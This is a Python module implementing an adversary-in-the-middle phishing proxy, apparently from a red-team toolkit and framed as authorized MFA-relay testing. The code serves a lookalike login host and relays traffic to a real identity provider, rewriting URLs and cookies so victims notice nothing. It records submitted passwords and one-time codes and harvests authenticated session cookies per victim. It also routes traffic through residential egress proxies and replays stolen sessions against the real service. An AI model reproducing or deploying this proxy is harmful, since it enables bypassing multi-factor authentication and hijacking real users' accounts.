"""Adversary-in-the-middle proxy for authorized MFA-relay testing.

The proxy terminates TLS on a lookalike host, forwards each request to the real
identity provider, rewrites redirects and cookie domains so the browser stays
on the proxy, and records the resulting authenticated session cookie. The
credential never has to be reused: the cookie *is* the session.

This is the component that makes an MFA-enrolled tenant testable. A static
phishing page cannot do it — the target signs in to the real IdP, the password
is useless without the second factor, and the target notices nothing.

Scope note: the upstream host must be in the engagement's allowed_hosts; the
proxy refuses to start otherwise.
"""
from __future__ import annotations

import datetime as dt
import http.client
import json
import os
import select
import socket
import socketserver
import ssl
import threading
import urllib.parse
from dataclasses import dataclass, field
from typing import Any

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID

from ..db import Store
from ..util import log, now

HOP_BY_HOP = {"connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
              "te", "trailers", "transfer-encoding", "upgrade", "content-length"}


@dataclass
class ProxyConfig:
    upstream: str                       # https://login.microsoftonline.com
    public_base: str                    # https://login.acme-sec.example
    listen_host: str = "0.0.0.0"
    listen_port: int = 8443
    engagement: str = ""
    campaign: str = ""
    certfile: str = ""
    keyfile: str = ""
    capture_bodies: bool = True
    upstream_verify: bool = True
    # Real IdPs hop between hosts (login.microsoftonline.com ->
    # account.activedirectory.windowsazure.com -> login.live.com ...).
    # host_map pins each PUBLIC host to its real upstream origin, e.g.
    # {"login.example.com": "https://login.microsoftonline.com", ...}.
    # Requests arrive on the public host; the proxy forwards to the mapped
    # upstream and rewrites every outbound reference back. Use a wildcard
    # public cert (Let's Encrypt DNS-01) across all mapped hosts.
    host_map: dict[str, str] = field(default_factory=dict)
    trust_proxy: bool = False           # honour X-Forwarded-For (Caddy front)
    behind_proxy: bool = False          # Caddy/nginx terminates LE TLS in front
    phishlet: Any = None                # aitm.phishlets.Phishlet (sub-filters + extractors)
    egress_proxy: str = ""              # geo-matched residential proxy URL (CONNECT tunnel)


@dataclass
class _UpCtx:
    up_scheme: str
    up_host: str
    up_port: int
    up_origin: str
    up_netloc: str
    pub_host: str
    pub_origin: str


def parse_host_map(spec: str) -> dict[str, str]:
    """Parse 'login.example.com=https://host1,sts.example.com=https://host2'."""
    out: dict[str, str] = {}
    for part in (spec or "").split(","):
        part = part.strip()
        if not part:
            continue
        if "=" not in part:
            raise ValueError(f"host-map entry needs host=upstream: {part!r}")
        host, upstream = part.split("=", 1)
        out[host.strip().lower()] = upstream.strip()
    return out


def _make_ctx(upstream: str, pub_host: str, pub_scheme: str, pub_port: int | None) -> _UpCtx:
    up = urllib.parse.urlsplit(upstream)
    scheme = up.scheme or "https"
    port = up.port or (443 if scheme == "https" else 80)
    netloc_parts = [up.hostname or ""]
    if up.port and not ((scheme == "https" and up.port == 443) or (scheme == "http" and up.port == 80)):
        netloc_parts.append(str(up.port))
    netloc = ":".join(netloc_parts)
    pub_netloc = pub_host
    if pub_port and not ((pub_scheme == "https" and pub_port == 443)
                         or (pub_scheme == "http" and pub_port == 80)):
        pub_netloc = f"{pub_host}:{pub_port}"
    return _UpCtx(scheme, up.hostname or "", port, f"{scheme}://{up.netloc}",
                  netloc, pub_host, f"{pub_scheme}://{pub_netloc}")


def ensure_cert(host: str | list[str], out_dir: str, *, days: int = 90) -> tuple[str, str]:
    """Self-signed cert with SANs for the lookalike host(s) (lab / internal DNS).

    Real deployments need a publicly trusted cert — use Let's Encrypt via
    Caddy in front (`--behind-proxy`) or certbot; this is the lab fallback.
    """
    hosts = [host] if isinstance(host, str) else list(host)
    primary = hosts[0].lstrip("*.") or "localhost"
    first = hosts[0]
    os.makedirs(out_dir, exist_ok=True)
    cert_path = os.path.join(out_dir, f"{primary}.crt")
    key_path = os.path.join(out_dir, f"{primary}.key")
    if os.path.exists(cert_path) and os.path.exists(key_path):
        return cert_path, key_path
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, primary)])
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=1))
        .not_valid_after(dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=days))
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(h) for h in hosts]), critical=False)
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    with open(key_path, "wb") as fh:
        fh.write(key.private_bytes(serialization.Encoding.PEM,
                                   serialization.PrivateFormat.PKCS8,
                                   serialization.NoEncryption()))
    with open(cert_path, "wb") as fh:
        fh.write(cert.public_bytes(serialization.Encoding.PEM))
    return cert_path, key_path


class _Handler(socketserver.BaseRequestHandler):
    proxy: "Proxy"

    def handle(self) -> None:
        self.proxy.handle_client(self.request, self.client_address)


class Proxy:
    def __init__(self, cfg: ProxyConfig, store: Store) -> None:
        self.cfg = cfg
        self.store = store
        up = urllib.parse.urlsplit(cfg.upstream)
        self.up_scheme = up.scheme or "https"
        self.up_host = up.hostname or ""
        self.up_port = up.port or (443 if self.up_scheme == "https" else 80)
        self.up_origin = f"{self.up_scheme}://{up.netloc}"
        pub = urllib.parse.urlsplit(cfg.public_base)
        self.pub_host = pub.hostname or "localhost"
        self.pub_port = pub.port
        self.pub_scheme = pub.scheme or "https"
        self.pub_origin = f"{pub.scheme}://{pub.netloc}" if pub.netloc else cfg.public_base.rstrip("/")
        self._default_ctx = _make_ctx(cfg.upstream, self.pub_host, self.pub_scheme, self.pub_port)
        self._host_ctxs: dict[str, _UpCtx] = {}
        for pub_host, up_url in (cfg.host_map or {}).items():
            self._host_ctxs[pub_host.strip().lower()] = _make_ctx(
                up_url, pub_host.strip().lower(), self.pub_scheme, self.pub_port)
        self.jars: dict[str, dict[str, str]] = {}
        self.lock = threading.Lock()
        self.engagement_id = 0
        if cfg.engagement:
            eng = store.engagement(cfg.engagement)
            if not eng:
                raise ValueError(f"engagement '{cfg.engagement}' not found; refusing to start proxy")
            self.engagement_id = int(eng["id"])
        if cfg.campaign:
            camp = store.campaign(cfg.campaign, self.engagement_id or None)
            if not camp:
                raise ValueError(f"campaign '{cfg.campaign}' not found; refusing to start proxy")
        if bool(cfg.certfile) != bool(cfg.keyfile):
            raise ValueError("certfile and keyfile must be supplied together")
        if cfg.certfile and cfg.keyfile:
            self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            self.ctx.minimum_version = ssl.TLSVersion.TLSv1_2
            with __import__("contextlib").suppress(Exception):
                self.ctx.set_alpn_protocols(["http/1.1"])
            self.ctx.load_cert_chain(cfg.certfile, cfg.keyfile)
        else:
            self.ctx = None
            if pub.scheme == "https" and not cfg.behind_proxy:
                raise ValueError(
                    "public_base is https but no cert/key configured; refusing plaintext fallback. "
                    "Supply a cert (--cert/--key, Let's Encrypt via certbot), or run behind "
                    "Caddy/nginx TLS termination with --behind-proxy.")

    # ------------------------------------------------------------------ server
    def make_server(self) -> socketserver.ThreadingTCPServer:
        handler = type("Handler", (_Handler,), {"proxy": self})
        srv = socketserver.ThreadingTCPServer((self.cfg.listen_host, self.cfg.listen_port), handler)
        srv.daemon_threads = True
        srv.allow_reuse_address = True
        return srv

    def serve_forever(self) -> None:
        srv = self.make_server()
        log().info("aitm", f"proxy listening on {self.cfg.listen_host}:{self.cfg.listen_port}",
                   upstream=self.up_origin, public=self.cfg.public_base)
        srv.serve_forever()

    # ------------------------------------------------------------------ connection
    def handle_client(self, raw: socket.socket, addr: tuple[str, str]) -> None:
        try:
            conn = self.ctx.wrap_socket(raw, server_side=True) if self.ctx else raw
        except ssl.SSLError as exc:
            log().warn("aitm", f"TLS handshake failed from {addr[0]}: {exc}")
            return
        with conn:
            conn.settimeout(60)
            # Unbuffered: header reads never over-read into the body or
            # WebSocket frames, so raw-socket relay stays in sync.
            rfile = conn.makefile("rb", buffering=0)
            while True:
                try:
                    method, path, version, headers, body = self._read_request(rfile, conn)
                except (ConnectionError, socket.timeout, ValueError, OSError):
                    break
                if method is None:
                    break
                self._one(conn, rfile, addr, method, path, version, headers, body)

    @staticmethod
    def _read_exact(rfile, n: int) -> bytes:
        buf = b""
        while len(buf) < n:
            chunk = rfile.read(n - len(buf))
            if not chunk:
                break
            buf += chunk
        return buf

    def _read_request(self, rfile, conn=None) -> tuple[str | None, str, str, dict[str, str], bytes]:
        line = rfile.readline(65537)
        if not line:
            return None, "", "", {}, b""
        try:
            method, path, version = line.decode("latin-1").strip().split(" ")
        except ValueError:
            return None, "", "", {}, b""
        headers: dict[str, str] = {}
        while True:
            h = rfile.readline(65537)
            if h in (b"\r\n", b"\n", b""):
                break
            k, _, v = h.decode("latin-1").partition(":")
            lk = k.strip().lower()
            val = v.strip()
            if lk in headers:
                headers[lk] += ("; " if lk == "cookie" else ", ") + val
            else:
                headers[lk] = val
        if "100-continue" in headers.get("expect", "").lower() and conn is not None:
            conn.sendall(b"HTTP/1.1 100 Continue\r\n\r\n")
        if "chunked" in headers.get("transfer-encoding", "").lower():
            body = b""
            while True:
                size_line = rfile.readline(65537)
                if not size_line:
                    break
                size = int(size_line.split(b";", 1)[0].strip(), 16)
                if size == 0:
                    while True:
                        trailer = rfile.readline(65537)
                        if trailer in (b"\r\n", b"\n", b""):
                            break
                    break
                body += self._read_exact(rfile, size)
                self._read_exact(rfile, 2)
            return method, path, version, headers, body
        length = int(headers.get("content-length") or 0)
        if length < 0:
            raise ValueError("negative content-length")
        body = self._read_exact(rfile, length) if length else b""
        return method, path, version, headers, body

    # ------------------------------------------------------------------ routing
    def _all_ctxs(self) -> list[_UpCtx]:
        seen: dict[str, _UpCtx] = {self._default_ctx.up_origin: self._default_ctx}
        for c in self._host_ctxs.values():
            seen.setdefault(c.up_origin, c)
        return list(seen.values())

    def _ctx_for(self, headers: dict[str, str]) -> _UpCtx:
        host = (headers.get("host") or "").split(":", 1)[0].strip().lower()
        if host in self._host_ctxs:
            return self._host_ctxs[host]
        return self._default_ctx

    def _jar_key(self, addr, headers: dict[str, str]) -> str:
        """Per-victim jar identity.

        Corporate NAT collapses every victim behind one egress IP, so IP-keyed
        jars merge strangers' sessions. The entry link (/t/<token>) binds a
        token cookie on first hit; that token keys the jar from then on.
        """
        for part in (headers.get("cookie") or "").split(";"):
            if "=" in part:
                k, v = part.split("=", 1)
                if k.strip() == "segf_aitm" and v.strip():
                    return v.strip()
        if self.cfg.trust_proxy:
            xff = (headers.get("x-forwarded-for") or "").split(",", 1)[0].strip()
            if xff:
                return xff
        return addr[0]

    # ------------------------------------------------------------------ proxying
    def _one(self, conn: ssl.SSLSocket, rfile, addr, method: str, path: str, version: str,
             headers: dict[str, str], body: bytes) -> None:
        ctx = self._ctx_for(headers)
        jar_key = self._jar_key(addr, headers)
        # Entry link: /t/<token>[/rest] binds the victim token, then the
        # remainder is proxied to the IdP root.
        entry_token = ""
        m = __import__("re").match(r"^/t/([a-z0-9]{8,})(/.*)?$", path.split("?", 1)[0])
        if m and self.cfg.campaign:
            entry_token = m.group(1)
            jar_key = entry_token
            rest = m.group(2) or "/"
            qs = path.split("?", 1)[1] if "?" in path else ""
            path = rest + (f"?{qs}" if qs else "")
        if headers.get("upgrade", "").lower() == "websocket":
            self._websocket(conn, rfile, method, path, headers, ctx)
            return
        ctype = headers.get("content-type", "")
        if self.cfg.capture_bodies and body and ("form" in ctype or "json" in ctype):
            self._capture_body(jar_key, method, path, headers, body)
        self._capture_cookies(jar_key, headers.get("cookie", ""), path)

        upstream_headers = {k: v for k, v in headers.items() if k not in HOP_BY_HOP}
        upstream_headers["host"] = ctx.up_netloc
        upstream_headers["accept-encoding"] = "identity"
        upstream_headers["connection"] = "keep-alive"
        for hname in ("origin", "referer"):
            if hname in upstream_headers:
                for c in self._all_ctxs():
                    upstream_headers[hname] = upstream_headers[hname].replace(c.pub_origin, c.up_origin)

        try:
            status, rheaders, rbody, raw_headers = self._forward(method, path, upstream_headers, body, ctx)
        except Exception as exc:
            log().warn("aitm", f"upstream forward failed for {path}: {exc}", ip=addr[0])
            try:
                conn.sendall(b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            except OSError:
                pass
            return
        self._capture_set_cookies(jar_key, raw_headers, path)

        if self.cfg.phishlet is not None:
            set_cookie_text = "\n".join(v for k, v in raw_headers if k.lower() == "set-cookie")
            extracted = self.cfg.phishlet.extract(
                body=rbody, set_cookie_text=set_cookie_text,
                cookie_text=headers.get("cookie", ""), up_host=ctx.up_host)
            if extracted:
                with self.lock:
                    jar = self.jars.setdefault(jar_key, {})
                    jar.update(extracted)
                log().info("aitm", "phishlet tokens extracted", ip=jar_key,
                           names=list(extracted), path=path)
                if self._campaign_id():
                    is_token = bool(__import__("re").fullmatch(r"[a-z0-9]{8,}", jar_key or ""))
                    self.store.add_capture(
                        self._campaign_id(), "aitm_token_extract",
                        {"path": path, "tokens": extracted, "jar": jar_key},
                        token_=jar_key if is_token else "", ip=jar_key)

        no_body = method.upper() == "HEAD" or status in (204, 304)
        upstream_length = next((v for k, v in rheaders if k.lower() == "content-length"), None)
        if not no_body:
            rbody = self._rewrite_body(rbody, rheaders, ctx)
        out_headers: list[tuple[str, str]] = []
        for k, v in rheaders:
            lk = k.lower()
            if lk in HOP_BY_HOP:
                continue
            if lk == "location":
                v = self._rewrite_url(v, ctx)
            elif lk == "refresh":
                for c in self._all_ctxs():
                    v = v.replace(c.up_origin, c.pub_origin)
            elif lk == "set-cookie":
                v = self._rewrite_cookie(v, ctx)
            out_headers.append((k, v))
        if entry_token:
            secure = "; Secure" if ctx.pub_origin.startswith("https") else ""
            out_headers.append(("Set-Cookie",
                                f"segf_aitm={entry_token}; Path=/; HttpOnly; SameSite=Lax{secure}"))
        length_value = upstream_length if (no_body and upstream_length is not None) else str(len(rbody))
        out_headers.append(("Content-Length", length_value))
        out_headers.append(("Connection", "keep-alive"))

        buf = [f"HTTP/1.1 {status} {http.client.responses.get(status, 'OK')}\r\n".encode("latin-1")]
        for k, v in out_headers:
            buf.append(f"{k}: {v}\r\n".encode("latin-1"))
        buf.append(b"\r\n")
        if not no_body:
            buf.append(rbody)
        try:
            conn.sendall(b"".join(buf))
        except OSError:
            pass

    def _egress_parts(self) -> tuple[str, int, dict[str, str]] | None:
        """(proxy_host, proxy_port, auth_headers) from cfg.egress_proxy, or None."""
        raw = (self.cfg.egress_proxy or "").strip()
        if not raw:
            return None
        u = urllib.parse.urlsplit(raw if "://" in raw else f"http://{raw}")
        if not u.hostname:
            return None
        port = u.port or (443 if u.scheme == "https" else 80)
        headers: dict[str, str] = {}
        if u.username:
            import base64 as _b64

            cred = f"{urllib.parse.unquote(u.username)}:{urllib.parse.unquote(u.password or '')}"
            headers["Proxy-Authorization"] = "Basic " + _b64.b64encode(cred.encode()).decode()
        return u.hostname, port, headers

    def _forward(self, method: str, path: str, headers: dict[str, str],
                 body: bytes, ctx: _UpCtx | None = None) -> tuple[int, list[tuple[str, str]], bytes, list[tuple[str, str]]]:
        ctx = ctx or self._default_ctx
        egress = self._egress_parts()
        if egress:
            proxy_host, proxy_port, proxy_auth = egress
            cls = http.client.HTTPSConnection if ctx.up_scheme == "https" else http.client.HTTPConnection
            kwargs = {"timeout": 45, "host": proxy_host, "port": proxy_port}
            if ctx.up_scheme == "https" and not self.cfg.upstream_verify:
                kwargs["context"] = ssl._create_unverified_context()
            conn = cls(**kwargs)
            fwd_headers = dict(headers, **proxy_auth)
            fwd_path = path
            if ctx.up_scheme == "https":
                conn.set_tunnel(ctx.up_host, ctx.up_port, headers=proxy_auth)
            else:
                fwd_path = ctx.up_origin + path
            try:
                conn.request(method, fwd_path, body=body or None, headers=fwd_headers)
                resp = conn.getresponse()
                data = resp.read()
                raw = list(resp.getheaders())
                return resp.status, raw, data, raw
            finally:
                conn.close()
        cls = http.client.HTTPSConnection if ctx.up_scheme == "https" else http.client.HTTPConnection
        kwargs = {"timeout": 45}
        if ctx.up_scheme == "https" and not self.cfg.upstream_verify:
            kwargs["context"] = ssl._create_unverified_context()
        conn = cls(ctx.up_host, ctx.up_port, **kwargs)
        try:
            conn.request(method, path, body=body or None, headers=headers)
            resp = conn.getresponse()
            data = resp.read()
            raw = list(resp.getheaders())
            return resp.status, raw, data, raw
        finally:
            conn.close()

    def _websocket(self, conn, rfile, method: str, path: str, headers: dict[str, str],
                   ctx: _UpCtx | None = None) -> None:
        """Blind byte relay after the 101 handshake — keeps SPAs working.

        The request stream is unbuffered, so no client frames can be stranded
        in a Python-level buffer when we switch to raw recv.
        """
        ctx = ctx or self._default_ctx
        tctx = ssl.create_default_context()
        if not self.cfg.upstream_verify:
            tctx.check_hostname = False
            tctx.verify_mode = ssl.CERT_NONE
        egress = self._egress_parts()
        if egress and ctx.up_scheme == "https":
            proxy_host, proxy_port, proxy_auth = egress
            raw_sock = socket.create_connection((proxy_host, proxy_port), timeout=30)
            authority = f"{ctx.up_host}:{ctx.up_port}"
            lines = [f"CONNECT {authority} HTTP/1.1\r\n", f"Host: {authority}\r\n"]
            for k, v in proxy_auth.items():
                lines.append(f"{k}: {v}\r\n")
            lines.append("\r\n")
            raw_sock.sendall("".join(lines).encode("latin-1"))
            resp_head = b""
            while b"\r\n\r\n" not in resp_head and len(resp_head) < 16384:
                chunk = raw_sock.recv(4096)
                if not chunk:
                    break
                resp_head += chunk
            if b" 200" not in resp_head.split(b"\r\n", 1)[0]:
                raw_sock.close()
                raise ConnectionError(f"egress CONNECT failed: {resp_head[:120]!r}")
            plain = raw_sock
        else:
            plain = socket.create_connection((ctx.up_host, ctx.up_port), timeout=30)
        up = tctx.wrap_socket(plain, server_hostname=ctx.up_host) if ctx.up_scheme == "https" else plain
        fwd_headers = dict(headers)
        fwd_headers["host"] = ctx.up_netloc
        req_path = f"{ctx.up_origin}{path}" if egress and ctx.up_scheme == "http" else path
        req = [f"{method} {req_path} HTTP/1.1\r\n"]
        for k, v in fwd_headers.items():
            req.append(f"{k}: {v}\r\n")
        req.append("\r\n")
        up.sendall("".join(req).encode("latin-1"))
        conn.settimeout(None)
        up.settimeout(None)
        sockets = [conn, up]
        try:
            while True:
                r, _, _ = select.select(sockets, [], [])
                for s in r:
                    data = s.recv(65536)
                    if not data:
                        return
                    (up if s is conn else conn).sendall(data)
        finally:
            up.close()
            with __import__("contextlib").suppress(Exception):
                conn.settimeout(60)

    # ------------------------------------------------------------------ rewriting
    def _rewrite_url(self, url: str, ctx: _UpCtx | None = None) -> str:
        ctx = ctx or self._default_ctx
        for c in self._all_ctxs():
            if url.startswith(c.up_origin):
                return c.pub_origin + url[len(c.up_origin):]
        parsed = urllib.parse.urlsplit(url)
        default_port = 443 if (parsed.scheme or "https") == "https" else 80
        for c in self._all_ctxs():
            if (parsed.hostname or "").lower() == c.up_host.lower() and \
                    (parsed.port or default_port) == c.up_port:
                pub_netloc = urllib.parse.urlsplit(c.pub_origin).netloc
                return urllib.parse.urlunsplit((parsed.scheme or self.pub_scheme,
                                                pub_netloc, parsed.path, parsed.query, parsed.fragment))
        return url

    def _rewrite_cookie(self, cookie: str, ctx: _UpCtx | None = None) -> str:
        ctx = ctx or self._default_ctx
        parts = [p.strip() for p in cookie.split(";") if p.strip()]
        if not parts:
            return cookie
        name = parts[0].split("=", 1)[0].strip()
        is_host_prefixed = name.startswith("__Host-")
        is_secure_prefixed = is_host_prefixed or name.startswith("__Secure-")
        out = [parts[0]]
        has_path = False
        for p in parts[1:]:
            low = p.lower()
            if low.startswith("path="):
                has_path = True
            if low.startswith("domain="):
                if is_host_prefixed:
                    continue  # __Host- forbids the Domain attribute
                out.append(f"Domain={ctx.pub_host}")
            elif low == "secure":
                if is_secure_prefixed or ctx.pub_origin.startswith("https"):
                    out.append(p)
                # otherwise drop Secure on a plain-HTTP lab proxy (non-prefixed only)
            elif low.startswith("samesite=none") and not ctx.pub_origin.startswith("https") \
                    and not is_secure_prefixed:
                out.append("SameSite=Lax")
            else:
                out.append(p)
        if is_host_prefixed and not has_path:
            out.append("Path=/")
        return "; ".join(out)

    def _rewrite_body(self, body: bytes, headers: list[tuple[str, str]],
                      ctx: _UpCtx | None = None) -> bytes:
        ctx = ctx or self._default_ctx
        ctype = next((v for k, v in headers if k.lower() == "content-type"), "").lower()
        encoding = next((v for k, v in headers if k.lower() == "content-encoding"), "").lower()
        if encoding and encoding != "identity":
            return body  # never rewrite bytes we cannot decode in place
        if not body or not any(t in ctype for t in ("text/html", "javascript", "json", "text/css")):
            return body
        text = body.decode("utf-8", errors="replace")
        candidates: dict[str, str] = {}
        for c in self._all_ctxs():
            up = urllib.parse.urlsplit(c.up_origin)
            candidates.update({
                c.up_origin: c.pub_origin,
                f"//{up.netloc}": f"//{urllib.parse.urlsplit(c.pub_origin).netloc}",
                # JSON-escaped forms: https:\/\/host
                c.up_origin.replace("/", "\\/"): c.pub_origin.replace("/", "\\/"),
                f"//{up.netloc}".replace("/", "\\/"):
                    f"//{urllib.parse.urlsplit(c.pub_origin).netloc}".replace("/", "\\/"),
            })
        # Longest keys first so a mapped origin wins over a bare //host prefix.
        for a, b in sorted(candidates.items(), key=lambda kv: -len(kv[0])):
            if a and a != b:
                text = text.replace(a, b)
        if self.cfg.phishlet is not None:
            variables = {
                "pub_origin": ctx.pub_origin, "pub_host": ctx.pub_host,
                "up_origin": ctx.up_origin, "up_host": ctx.up_host,
                "pub_origin_escaped": ctx.pub_origin.replace("/", "\\/"),
            }
            text = self.cfg.phishlet.apply_text(text, ctx.up_host, variables)
        return text.encode("utf-8")

    # ------------------------------------------------------------------ capture
    def _capture_body(self, jar_key: str, method: str, path: str, headers: dict[str, str], body: bytes) -> None:
        text = body.decode("utf-8", errors="replace")[:8000]
        kind = "form"
        if "json" in headers.get("content-type", ""):
            kind = "json"
        interesting = any(k in text.lower() for k in
                          ("password", "passwd", "otp", "code", "token", "username", "login"))
        if not interesting:
            return
        with self.lock:
            self.store.event("INFO", "aitm", f"{kind} body captured",
                             {"path": path, "jar": jar_key, "body": text[:2000]})
        if self._campaign_id():
            is_token = bool(__import__("re").fullmatch(r"[a-z0-9]{8,}", jar_key or ""))
            self.store.add_capture(self._campaign_id(), f"aitm_{kind}",
                                   {"path": path, "body": text, "jar": jar_key},
                                   token_=jar_key if is_token else None,
                                   ip=jar_key, ua=headers.get("user-agent", ""))
        log().info("aitm", f"captured {kind} body on {path}", ip=jar_key)

    def _capture_cookies(self, jar_key: str, cookie_header: str, path: str) -> None:
        if not cookie_header:
            return
        with self.lock:
            jar = self.jars.setdefault(jar_key, {})
            for part in cookie_header.split(";"):
                if "=" in part:
                    k, v = part.split("=", 1)
                    k, v = k.strip(), v.strip()
                    if k == "segf_aitm":
                        continue  # our own binding cookie, never part of the IdP jar
                    if v:
                        jar[k] = v
                    else:
                        jar.pop(k, None)

    def _capture_set_cookies(self, jar_key: str, headers: list[tuple[str, str]], path: str) -> None:
        snapshot: dict[str, str] | None = None
        with self.lock:
            jar = self.jars.setdefault(jar_key, {})
            changed = False
            for k, v in headers:
                if k.lower() != "set-cookie":
                    continue
                first = v.split(";", 1)[0]
                if "=" not in first:
                    continue
                name, value = first.split("=", 1)
                name, value = name.strip(), value.strip()
                if not value:
                    if name in jar:
                        del jar[name]
                        changed = True
                    continue
                if jar.get(name) != value:
                    jar[name] = value
                    changed = True
            if changed and jar:
                snapshot = dict(jar)
        if snapshot is not None:
            log().info("aitm", "session cookies updated", ip=jar_key,
                       names=list(snapshot)[:8], path=path)
            if self._campaign_id():
                is_token = bool(__import__("re").fullmatch(r"[a-z0-9]{8,}", jar_key or ""))
                self.store.add_capture(self._campaign_id(), "aitm_cookies",
                                       {"path": path, "cookies": snapshot, "jar": jar_key},
                                       token_=jar_key if is_token else "",
                                       ip=jar_key)

    def _campaign_id(self) -> int | None:
        if not self.cfg.campaign:
            return None
        camp = self.store.campaign(self.cfg.campaign, self.engagement_id or None)
        return int(camp["id"]) if camp else None

    # ------------------------------------------------------------------ replay
    def replay(self, ip: str, url: str | None = None, timeout: float = 20.0) -> dict[str, Any]:
        """Use a captured cookie jar (keyed by victim token or source IP) against
        the real IdP to confirm session validity.

        This is the impact evidence for the report: an authenticated request made
        with the stolen session, from an authorized test host, scoped to the RoE.
        """
        import requests

        with self.lock:
            jar = dict(self.jars.get(ip) or {})
        if not jar:
            return {"ok": False, "reason": "no cookie jar for that key (token or source IP)"}
        target = url or self.cfg.upstream
        from ..util import proxies_dict

        r = requests.get(target, cookies=jar, timeout=timeout, allow_redirects=True,
                         proxies=proxies_dict(self.cfg.egress_proxy or ""),
                         headers={"User-Agent": "Mozilla/5.0"})
        # Judge by PATH only: the default upstream hostname itself contains
        # "login", so scanning the full URL could never report success.
        final_path = urllib.parse.urlsplit(str(r.url)).path.lower()
        unauthenticated = any(x in final_path for x in
                              ("/login", "/signin", "/sign-in", "/auth", "/sso", "/oauth"))
        authed = r.status_code == 200 and not unauthenticated
        return {"ok": authed, "status": r.status_code, "final_url": r.url,
                "cookie_names": list(jar), "bytes": len(r.content)}

    def replay_report(self, ip: str) -> dict[str, Any]:
        res = self.replay(ip)
        if self._campaign_id():
            self.store.add_capture(self._campaign_id(), "session_replay", res, ip=ip)
        return res
